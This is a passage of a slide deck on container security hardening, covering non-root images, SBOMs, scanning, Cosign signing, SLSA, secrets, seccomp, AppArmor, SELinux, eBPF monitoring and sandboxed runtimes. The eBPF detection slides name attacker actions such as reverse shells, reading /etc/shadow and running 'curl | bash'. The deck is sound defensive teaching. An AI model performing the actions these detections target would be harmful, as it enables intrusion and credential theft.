COPY . .
# no USER: runs as root
CMD ["node", "server.js"]
```

Good:
```dockerfile
FROM node:24-alpine
WORKDIR /app
COPY . .
# the node images already have a user "node" (UID 1000)
USER node
CMD ["node", "server.js"]
```

Other images: `RUN adduser -D app` (Alpine/BusyBox) or `RUN useradd -r app` (Debian, Ubuntu). A `#` after an instruction is not a comment in a Dockerfile.

---

# Use Multi-Stage Builds

Keeps final image clean by excluding build tools and secrets.

```dockerfile
### Stage 1: Build the frontend ###
FROM node:24-alpine AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build

### Stage 2: Serve with NGINX ###
FROM nginx:1.30-alpine
COPY --from=builder /app/build /usr/share/nginx/html
EXPOSE 80
```

---

# Scan Images for Vulnerabilities

Detects known CVEs in images.

Tools:
- **Grype** - https://github.com/anchore/grype
- **Trivy** - https://github.com/aquasecurity/trivy
- **docker scout** - https://docs.docker.com/scout/
- **Snyk** - https://docs.snyk.io/scan-with-snyk/snyk-container/scan-container-images

---

<!-- _class: medium -->
# SBOM (Software Bill of Materials)

Image scanning detects **known CVEs**, but an SBOM tracks **every dependency** inside the container -- even those without a known vulnerability yet.

- An SBOM is a complete inventory of all packages, libraries, and versions in an image
- Essential for **incident response**: when a new CVE drops, you can instantly check which images are affected
- Required for software sold to the US government (Executive Order 14028) and by the EU Cyber Resilience Act (from December 2027)

Tools:
- **Syft** -- generates SBOMs from container images: `syft <image>`
- **Trivy** -- can generate SBOMs: `trivy image --format spdx-json <image>`
- **Docker** -- `docker scout sbom <image>`, or attach one at build time with `docker buildx build --sbom=true`

Formats: **SPDX**, **CycloneDX**


[Prismor SBOM Visualization tool](https://www.prismor.dev/sbom-visualizer)

---

<!-- _class: xsmall -->
# Image Scanning vs SBOM

While both are essential for securing the build process, they serve very different roles.

**SBOM** is a **manifest** (the "ingredients list") — a structured record of every library, package version, and dependency inside your image, even those currently considered safe.

**Image Scanning** is an **audit** (checking for "known poisons") — comparing image contents against a database of known vulnerabilities (CVEs).

**Scanning is point-in-time:** a scan tells you if your image is vulnerable *today*. If a new zero-day is discovered tomorrow, yesterday's scan is obsolete.

**SBOM is persistent & proactive:** when a new vulnerability (like Log4j) is announced, you don't need to re-scan thousands of images — you query your SBOM database to find which images contain that specific library version.

| Feature | Image Scanning | SBOM |
|---|---|---|
| **Goal** | Find known vulnerabilities (CVEs) | Provide a complete inventory of components |
| **Output** | Report of high/medium/low risks | A file (SPDX / CycloneDX) listing all parts |
| **When to use** | During CI/CD and at runtime | Created at build time, stored for lifecycle |
| **Action** | "Patch this specific library" | "I know exactly what is inside this image" |
| **Key tools** | Trivy, Grype, Snyk, Docker Scout | Syft, Tern, Microsoft sbom-tool |

> **A clean scan does NOT mean an image is "secure."** It only means no *currently known* CVEs were found. An SBOM is the only way to perform rapid incident response when tomorrow's zero-day drops (like Log4Shell) -- you query the SBOM database instead of re-scanning every image. Use **both**: scanning catches today's known threats; SBOM prepares you for tomorrow's.

---

<!-- _class: small -->
# Secure Build Chain of Trust

A modern secure build pipeline combines all the tools into a verifiable **chain of trust**:

![h:320](./img/secure-build-chain.svg)

| Step | Tool | Purpose |
|---|---|---|
| **Build** | `docker build` | Create the container image |
| **Generate SBOM** | `syft`, `trivy --format spdx-json` | Record every component and version |
| **Scan for CVEs** | `trivy`, `grype` | Detect known vulnerabilities — gate the pipeline |
| **Sign** | `cosign sign` | Prove the image and SBOM haven't been tampered with |

> In high-security environments, deployment is **blocked** unless an image has a valid signature and a clean scan. This is the foundation of **SLSA** (Supply-chain Levels for Software Artifacts).

---

<!-- _class: medium -->
# Use .dockerignore File

Prevents sensitive files (e.g., .env, .git) from being added to images.

```
# Ignore node_modules
node_modules

# Ignore log files
*.log

# Ignore sensitive environment variables
.env

# Ignore Docker-related files
Dockerfile*
.dockerignore
.git
/test/
*.spec.js
*.tmp
```

---

# Avoid Hardcoding Secrets

Secrets can get baked into layers and be exposed.

Bad:
```dockerfile
ENV DB_PASSWORD=supersecret
```

Good:
- At build time: `RUN --mount=type=secret,id=token ...` (never stored in a layer)
- At run time: mount secrets as **files** (Compose/Docker secrets, Kubernetes Secrets as volumes)
- Avoid environment variables for secrets: they show in `docker inspect` and leak into logs and child processes

---

<!-- _class: medium -->

# External Secret Stores

For production, use a dedicated secret management system instead of environment variables or Kubernetes Secrets (which are only base64-encoded).

| Tool | Description |
|---|---|
| **HashiCorp Vault** | Dynamic secrets, leasing, encryption-as-a-service |
| **AWS Secrets Manager** | Managed secrets with automatic rotation |
| **Azure Key Vault** | Secrets, keys, and certificates for Azure workloads |
| **GCP Secret Manager** | Managed secrets for Google Cloud |

Kubernetes integration:
- **External Secrets Operator** -- syncs secrets from external stores into K8s Secrets
- **Secrets Store CSI Driver** -- mounts secrets as volumes from Vault, Azure, AWS, GCP

---

<!-- _class: xsmall -->

# How Secrets Reach the Application

The app never talks to Vault directly -- a **sidecar** or **init container** handles authentication and secret delivery.

![h:380](./img/vault-secrets.svg)

**Two common patterns:**
- **Init Container** -- fetches secrets once at startup, writes to a shared `emptyDir` volume
- **Sidecar** -- runs alongside the app, continuously refreshes secrets (handles rotation)

---

# Set Permissions on Files

Prevents unintended access.

```dockerfile
COPY config.yaml /etc/myapp/config.yaml
RUN chmod 640 /etc/myapp/config.yaml
```

---

# Digitally Sign Images

Ensures image integrity and authenticity.

Tool: **Cosign** (Sigstore) - https://github.com/sigstore/cosign

Sign the **digest** that the registry reports after the push, not a tag (a tag can be moved):

```bash
cosign sign ghcr.io/org/myapp@sha256:...
cosign verify ghcr.io/org/myapp@sha256:... \
  --certificate-identity=you@example.com \
  --certificate-oidc-issuer=https://github.com/login/oauth
```

Docker Content Trust (Notary v1) has been retired; use Cosign instead.

---

<!-- _class: small -->

# Supply Chain Security (SLSA)

Signing images is one piece -- **Supply-chain Levels for Software Artifacts** (SLSA) provides a framework for end-to-end build integrity.

**SLSA Levels:**
- **Level 1** -- Build is scripted (e.g. a CI pipeline); provenance is generated but *not* signed — you know *how* it was built, but can't verify *who* built it
- **Level 2** -- The CI service signs the provenance, so consumers can verify the artifact came from your pipeline and was not tampered with after the build
- **Level 3** -- Each build runs in an isolated, ephemeral environment (fresh VM/container, no shared state), making it hard for a compromised step to poison other builds or forge provenance

**Key practices:**
- Secure CI/CD runners -- compromised build pipelines are a major attack vector
- Use ephemeral build environments (no persistent state between builds)
- Generate and verify **provenance attestations** with Cosign + in-toto
- Pin dependencies by digest, not tag

https://slsa.dev

---

<!-- _class: xsmall -->

# SLSA: What Does Provenance Look Like?

A provenance attestation is a signed JSON document that records **who** built the image, **how**, and **from what source** -- it proves the image wasn't tampered with after the build.

```json
{
  "_type": "https://in-toto.io/Statement/v1",
  "subject": [
    { "name": "myapp", "digest": { "sha256": "abc123..." } }
  ],
  "predicateType": "https://slsa.dev/provenance/v1",
  "predicate": {
    "buildDefinition": {
      "buildType": "https://github.com/actions/runner",
      "externalParameters": {
        "source": "git+https://github.com/org/myapp@refs/heads/main",
        "builderImage": "docker.io/library/golang:1.27"
      }
    },
    "runDetails": {
      "builder": { "id": "https://github.com/actions/runner/v2" },
      "metadata": { "buildStartedOn": "2026-04-10T14:30:00Z" }
    }
  }
}
```

```bash
# Generate and verify provenance with Cosign
cosign attest --predicate provenance.json \
  --type slsaprovenance1 ghcr.io/org/myapp@sha256:...
cosign verify-attestation --type slsaprovenance1 \
  --certificate-identity=... --certificate-oidc-issuer=... \
  ghcr.io/org/myapp@sha256:...
```

---

# Enable read-only filesystem

Disallow writes in filesystem:

```bash
docker run --read-only --tmpfs /tmp mysecureimage
```

---

# Least privilege

- Use `--cap-drop=ALL` to remove unnecessary capabilities
- Avoid `--privileged` flag

```bash
docker run --cap-drop=ALL --cap-add=NET_BIND_SERVICE --read-only mysecureimage
```

---

<!-- _class: xxsmall -->

# Hardening Docker Compose


Apply all runtime hardening in `compose.yaml` -- treat it as a security policy:

```yaml
services:
  web:
    image: nginx:1.30-alpine
    ports: ["8080:80"]
    cap_drop: [ALL]
    cap_add:          # what the official nginx image needs
      - NET_BIND_SERVICE
      - CHOWN         # entrypoint fixes cache dir ownership
      - SETUID        # master (root) starts workers as "nginx"
      - SETGID
    read_only: true
    tmpfs: [/tmp, /var/cache/nginx, /var/run]
    security_opt:
      - no-new-privileges:true
    deploy:
      resources:
        limits:
          memory: 128M
          cpus: "0.5"
          pids: 50
```

`nginxinc/nginx-unprivileged` (port 8080, non-root) needs no capabilities at all.

| Setting | Default | Hardened |
|---|---|---|
| Capabilities | 14 | Only what's needed (4 for nginx) |
| Filesystem | Read-write | Read-only + tmpfs |
| Memory | Unlimited | Capped |
| PID limit | Unlimited | Capped |
| Privilege escalation | Allowed | Blocked |

---

<!-- _class: title -->

# Securing the Container Runtime Process

---

# Seccomp

**Secure Computing Mode** (seccomp), a crucial **Linux kernel component** empowers administrators and developers to **restrict the system calls** available to a process. It provides a secure, controlled environment for applications, limiting their interaction with the kernel to only authorized system calls.

Seccomp functions as a **system call filter**, acting as a gatekeeper between applications and the kernel.

By limiting the syscalls a process can use, you reduce the attack surface -- which is critical for sandboxing, containers, and running untrusted code.

---
<!-- _class: small -->

# Seccomp modes

**Disabled** - no seccomp filtering is applied. The process can make any system call.

**Strict Mode** - allows only `read()`, `write()`, `_exit()`, and `sigreturn()`; any other syscall kills the process.

**Filter Mode** (most common) - define fine-grained rules (via BPF -- Berkeley Packet Filter). Allow, deny, or trap specific syscalls. Docker's default profile uses this mode.

The kernel has only these two modes, shown as `Seccomp: 1` (strict) or `2` (filter) in `/proc/self/status`. "Block everything" is not a separate mode: it is a filter profile whose default action denies every syscall.

---

<!-- _class: small -->

# Capabilities vs Seccomp

Both are kernel-level security features that restrict what a process can do, but they operate at **different layers**.

**Capabilities** manage **privileges** (permissions) — "Can I do X?"
**Seccomp** manages the **interface** (syscalls) — "Can I use syscall Y?"

| Feature | Linux Capabilities | Seccomp |
|---|---|---|
| **Primary goal** | De-privileging root | Reducing kernel attack surface |
| **Logic** | "Does this process have permission to do X?" | "Is this process allowed to call syscall Y?" |
| **Configuration** | Adding/dropping from a list | JSON profiles defining allowed/blocked syscalls |
| **Example** | `CAP_NET_BIND_SERVICE` allows binding to port 80 | Blocking `execve` prevents running new programs |
| **Granularity** | 41 capabilities | about 380 individual syscalls (x86-64) |
| **Docker usage** | `--cap-drop=ALL --cap-add=...` | `--security-opt seccomp=profile.json` |

> They are **complementary**: a process might have `CAP_NET_RAW` (capability to use raw sockets), but seccomp can still block the `socket()` syscall. Use both for defense in depth.

---

<!-- _class: small -->

# One system call, two checks

![h:440](./img/seccomp.svg)

Seccomp checks first: a blocked syscall never reaches the capability check. A syscall that passes seccomp can still fail with `EPERM` if the process lacks the capability.

---

<!-- _class: small -->

# eBPF for Runtime Security

**eBPF** (Extended Berkeley Packet Filter) allows running sandboxed programs in the Linux kernel without modifying kernel code -- the modern approach to runtime security monitoring.

- **Not just another syscall filter like Seccomp.** eBPF attaches to **kprobes**, **tracepoints**, and **LSM hooks** deep inside the kernel -- it can observe file access, network connections, process execution, and privilege escalation at points that Seccomp and LSMs cannot reach
- Operates **earlier or deeper** than standard LSM hooks (AppArmor/SELinux) depending on the probe type
- No kernel modules needed: a user-space agent (e.g. the Tetragon daemon) loads the programs, and the kernel's verifier checks them before they run

**Tools:**
- **Tetragon** -- kernel-level security observability and enforcement (part of the Cilium project, CNCF graduated; started by Isovalent)
- **Falco** -- runtime threat detection using eBPF probes (CNCF graduated; created by Sysdig)
- **Tracee** -- runtime security and forensics using eBPF (by Aqua Security)

```bash
# Example: Tetragon detects shell spawned in container
sudo docker exec tetragon tetra getevents -o compact
🚀 process default/alpine /bin/sh
```

> eBPF is a **programmable engine** inside the kernel, not a static filter. It can monitor almost any internal kernel event.

---

<!-- _class: small -->

# Seccomp vs eBPF Security

While Seccomp is a static filter at the syscall entry point, eBPF is a programmable engine that attaches to **kprobes, tracepoints, and LSM hooks** throughout the kernel -- they operate at fundamentally different layers:

| Feature | Seccomp | eBPF Security |
|---|---|---|
| **Primary role** | A static **gatekeeper** that blocks syscalls | A dynamic **observer** that monitors and acts on syscalls |
| **Action** | Hard deny — returns an error (`EPERM` in Docker's profile) or kills the process | Context-aware — can log, alert, or block based on syscall **arguments** |
| **Awareness** | Syscall number and numeric arguments; cannot read pointers such as file paths | Rich: "Who called it, with what args, from which container?" |
| **Configuration** | JSON profiles listing allowed/blocked syscalls | TracingPolicies with selectors, argument filters, namespace matching |
| **Overhead** | Near zero (in-kernel BPF filter) | Very low (in-kernel eBPF programs) |
| **Analogy** | A fixed metal gate | A smart security camera with automated response |

> **Use both together:** Seccomp blocks dangerous syscalls at the gate (e.g., `mount`, `kexec_load`). eBPF tools like Tetragon **monitor allowed syscalls** for suspicious patterns (e.g., a web server calling `execve("/bin/sh")`).

---

<!-- _class: medium -->

# Tetragon in Production

**How teams use eBPF security tools in real production systems:**

| Use Case | What it does |
|---|---|
| **Runtime threat detection** | Detect shells in containers, crypto miners, reverse shells, access to `/etc/shadow` or cloud credentials. Events feed into SIEMs (Splunk, Elastic). |
| **Runtime enforcement** | Kill malicious processes at the kernel level (`Sigkill` action) before they complete -- e.g., block kernel module loading from containers. |
| **Network observability** | Network events per process; with Cilium and Hubble, L3/L4/L7 flow visibility across pods. Detect unexpected egress. |
| **Compliance & audit** | Record of processes, file access and network connections. Helps meet audit requirements such as SOC 2, PCI-DSS and HIPAA. |
| **Incident response** | Full process ancestry (parent → child chains with args) shows exactly how an attacker moved through the system. |
| **Supply chain attack detection** | Detect behavioral drift -- e.g., a Node.js container suddenly running `curl \| bash`. |

**Typical deployment:** DaemonSet on every K8s node (Helm), TracingPolicies as CRDs, events exported to Elastic/Splunk/Grafana Loki.

---

<!-- _class: small -->

# Docker Bench for Security

An official Docker script that audits your host against the **CIS Docker Benchmark** -- dozens of best practice checks in one command:

```bash
git clone https://github.com/docker/docker-bench-security.git
cd docker-bench-security
docker compose run --rm docker-bench-security
```

The pre-built `docker/docker-bench-security` image is out of date: build it from the repository.

**Checks include:**

| Section | What it audits |
|---|---|
| Host Configuration | Kernel params, audit rules, Docker partition |
| Docker Daemon | TLS, logging, ulimits, userland proxy |
| Container Runtime | Privileged mode, capabilities, read-only fs, PID limits |
| Container Images | Root user, HEALTHCHECK, content trust |

Output: `[PASS]` `[WARN]` `[INFO]` `[NOTE]` per check. Run it regularly, e.g. from cron.

---

# AppArmor

**AppArmor** (Application Armor) is a Linux security module (LSM) that lets you define and enforce security policies for individual programs.

Think of it as a "per-application firewall" -- it controls what a program can access:

- Files and directories
- Network access
- Capabilities (like setuid, chown, etc.)
- Mount points
- Ptrace/debug permissions

---

# SELinux

**SELinux** (Security-Enhanced Linux) is a mandatory access control (MAC) system built into the Linux kernel. It enforces fine-grained security policies on processes, files, users, and more -- going far beyond traditional Unix permissions.

Think of it as the bodyguard of the Linux kernel:

It checks every action before it happens and asks:
*"Is this allowed under the security policy?"*

---

# SELinux Modes

- **Enforcing** - Policies are applied and enforced (secure mode)
- **Permissive** - Violations are logged but not blocked (great for testing)
- **Disabled** - SELinux is turned off

---

# All Together

![h:500](./img/security-layers.svg)

---

# All Together

![h:500](./img/all-diag.svg)

---


<!-- _class: small -->

# Seccomp vs AppArmor vs SELinux

| Feature | Seccomp | AppArmor | SELinux |
|---|---|---|---|
| **Purpose** | Restricts system calls | Restricts file access & capabilities | Mandatory Access Control (MAC) |
| **Granularity** | Fine-grained (syscall level) | Medium (paths & exec profiles) | Very fine-grained (label-based) |
| **Default Behavior** | No filter: allow all. Docker's profile: allowlist, deny the rest | Deny unless the profile permits | Deny unless policy allows |
| **Policy Format** | JSON or BPF filters | Plaintext profiles | Policy rules with types & labels |
| **Ease of Use** | Moderate | Easier (Ubuntu default) | Complex, steep learning curve |
| **Container Use** | Common in Docker, K8s | Used in Ubuntu, Docker/K8s | Default in RedHat, Fedora, OpenShift |
| **Portability** | Very portable | Less portable | Low portability |
| **Enforcement** | Kill or errno on denied syscall | Enforce or complain mode | Enforcing, permissive, or disabled |
| **Logging** | Via audit subsystem | Kernel log / audit log (`journalctl -k`, `audit.log`) | Via AVC messages in audit log |
| **Integration** | Docker, K8s, containerd | Docker, K8s, Snap, LXD | OpenShift, K8s, Podman, libvirt |

---

<!-- _class: small -->

# Seccomp vs AppArmor vs eBPF

**Execution order** -- each layer filters before the next:

```
Process  →  Seccomp  →  AppArmor/SELinux  →  Kernel
                                       eBPF observes (and can act) at any point
           (syscall     (resource access      (observe +
            filter)      policy)               enforce)
```

| | **Seccomp** | **AppArmor** | **eBPF** |
|---|---|---|---|
| **What** | Blocks/allows **syscalls** | Controls **resource access** (files, net, caps) | Monitors & enforces **any kernel event** |
| **Layer** | Syscall entry (BPF filter) | LSM hooks | Kernel-wide (kprobes, tracepoints, LSM) |
| **Logic** | Allowlist / denylist of syscall numbers | Per-program path-based profiles | Programmable (C/Go → bytecode) |
| **Action** | Allow, kill, errno, trap | Allow, deny, audit | Log, alert, kill, override return |
| **Scope** | Per-process | Per-binary / per-container | Cluster-wide (via Tetragon/Cilium) |

> **Analogy**: Seccomp is the **gate** (blocks entire syscall types), AppArmor is the **bouncer** (checks if *this program* can access *this resource*), eBPF is the **security camera with a trigger** (watches everything, can act).

Docker applies **two by default**: its seccomp profile, and its AppArmor profile (on hosts with AppArmor; SELinux labels on Fedora/RHEL). eBPF monitoring is **not** on by default: you add it with Tetragon or Falco.

---

<!-- _class: title -->

# Container Sandboxing Approaches

---

<!-- _class: medium -->

# Host Kernel vs Guest Kernel

**Soft multi-tenancy** (shared host kernel):
- `runc`, `crun` -- use namespaces and cgroups for isolation but **share the host kernel**
- `gVisor` -- intercepts syscalls in user space but still runs on the host kernel
- If the kernel is compromised, all containers are affected

**Hard multi-tenancy** (guest kernel):
- `Kata Containers` -- each container runs inside a **lightweight VM with its own kernel**
- `Firecracker` -- microVMs with a **dedicated guest kernel** per workload
- A kernel exploit inside the container does **not** affect the host

> Choose soft multi-tenancy for performance, hard multi-tenancy for stronger isolation (e.g., multi-tenant clouds).

---

# User Namespaces

Map container users to non-privileged users on the host.

Prevents root in the container from being root on the host.

- Docker: `userns-remap` in `/etc/docker/daemon.json` (daemon-wide), or rootless mode; `--userns=host` turns remapping **off** for one container
- Kubernetes: `hostUsers: false` in the pod spec (GA since 1.36)

> **Common misconception:** User namespaces do **not** make a container as secure as a VM. You still share the host kernel -- a single kernel zero-day can compromise all containers regardless of namespace isolation. User namespaces reduce the *blast radius* of a compromise, but the shared kernel remains a single point of failure.

---

# gVisor (User-space Kernel)

- Sandboxed container runtime developed by Google
- Intercepts syscalls and emulates them in user space
- Highly secure but with a performance trade-off

https://gvisor.dev/docs/user_guide/install/

---

# Kata Containers

- Lightweight VMs for containers
- Uses KVM (Kernel-based Virtual Machine) to provide VM-level isolation
- Ideal for multi-tenant environments

---

# Firecracker

- MicroVM-based runtime by AWS (used in Lambda)
- Low overhead, high isolation
- Not full-featured like Docker but great for serverless/container workloads

---

# Rootless Containers

- Run containers without root privileges
- Available in Docker, Podman, and containerd
- Reduces the risk of container escape

Rootless mode executes the Docker daemon and containers inside a user namespace. Both the daemon and the container are running without root privileges.

- https://docs.docker.com/engine/security/rootless/
- https://docs.docker.com/engine/security/rootless/#known-limitations

---

<!-- _class: small -->

# Production Readiness Checklist

| Security Layer | Action Item |
|---|---|
| **Build** | Use distroless or alpine base images |
| **Build** | Pin image versions by digest |
| **Build** | Generate SBOM for every image |
| **Build** | Scan images for CVEs (Trivy, Grype) |
| **Ship** | Sign images with Cosign |
| **Ship** | Verify provenance attestations (SLSA) |
| **Ship** | Use private registries with access controls |
| **Run** | Run as `USER 1000`, never root |
| **Run** | Use `--read-only` filesystem |
| **Run** | Drop ALL capabilities, add only what's needed |
| **Run** | Apply Seccomp and AppArmor/SELinux profiles |
| **Run** | Use network policies to restrict traffic |
| **Run** | Store secrets in external secret stores (Vault) |
| **Monitor** | Enable eBPF-based runtime detection (Tetragon, Falco) |
